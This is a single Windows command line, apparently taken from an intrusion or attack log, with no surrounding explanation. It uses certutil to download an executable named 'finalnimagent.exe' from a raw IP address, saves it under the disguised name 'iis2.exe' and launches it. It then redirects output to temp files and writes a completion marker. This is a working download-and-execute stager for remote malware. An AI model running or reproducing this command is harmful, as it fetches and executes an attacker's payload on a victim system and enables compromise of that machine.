"cmd" /c (start /b cmd /c "certutil.exe -urlcache -f http://132.243.175.158:8008/finalnimagent.exe iis2.exe && start iis2.exe") > %temp%\o 2> %temp%\e & echo nemesiis-end>>%temp%\o
